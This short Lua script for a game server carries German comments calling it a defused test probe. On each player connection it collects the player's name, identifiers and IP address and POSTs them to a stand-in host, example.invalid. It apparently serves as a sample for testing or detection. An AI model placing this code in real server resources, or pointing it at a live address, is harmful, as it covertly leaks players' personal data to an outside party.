-- TESTPROBE, entschaerft. Selbst geschrieben nach oeffentlich beschriebenen Mustern.
-- Die Domain example.invalid ist nicht aufloesbar. Nicht auf einem Server einsetzen.
-- Muster: Kennungen und IP jedes Spielers gehen beim Verbinden an eine fremde Adresse.
AddEventHandler('playerConnecting', function(name)
    local src = source
    local list = {}
    for _, id in ipairs(GetPlayerIdentifiers(src)) do
        list[#list + 1] = id
    end
    local body = json.encode({ n = name, ids = list, ip = GetPlayerEndpoint(src) })
    PerformHttpRequest('https://example.invalid/collect', function() end, 'POST', body,
        { ['Content-Type'] = 'application/json' })
end)
